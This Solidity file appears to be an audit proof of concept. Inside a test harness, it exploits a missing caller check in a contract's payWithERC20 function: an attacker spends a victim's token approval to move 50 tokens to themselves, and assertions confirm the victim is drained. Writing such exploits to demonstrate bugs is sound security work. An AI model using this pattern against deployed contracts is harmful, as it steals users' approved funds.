// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_580_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xB0B);
        address victim = address(0xCAFE);
        address sanityUser = address(0x1234);
        address sanityRecipient = address(0x5678);

        _impact("token_decimals", 18);

        // Self-approval sanity check: arbitrary caller can invoke payWithERC20
        mockToken.mint(sanityUser, 100e18);
        vm.prank(sanityUser);
        mockToken.approve(address(blueprint), 100e18);
        vm.prank(sanityUser);
        blueprint.payWithERC20(address(mockToken), 10e18, sanityUser, sanityRecipient);
        assertEq(mockToken.balanceOf(sanityRecipient), 10e18, "self-approval transfer failed");

        // Victim approves the protocol token (normal setup)
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attacker drains victim's approved tokens to themselves
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("payWithERC20(address,uint256,address,address)")),
            address(mockToken),
            50e18,
            victim,
            attacker
        );
        bool ok = _bypass("payWithERC20FromVictim", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(mockToken.balanceOf(victim), 50e18, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), 50e18, "attacker did not gain");
    }
}
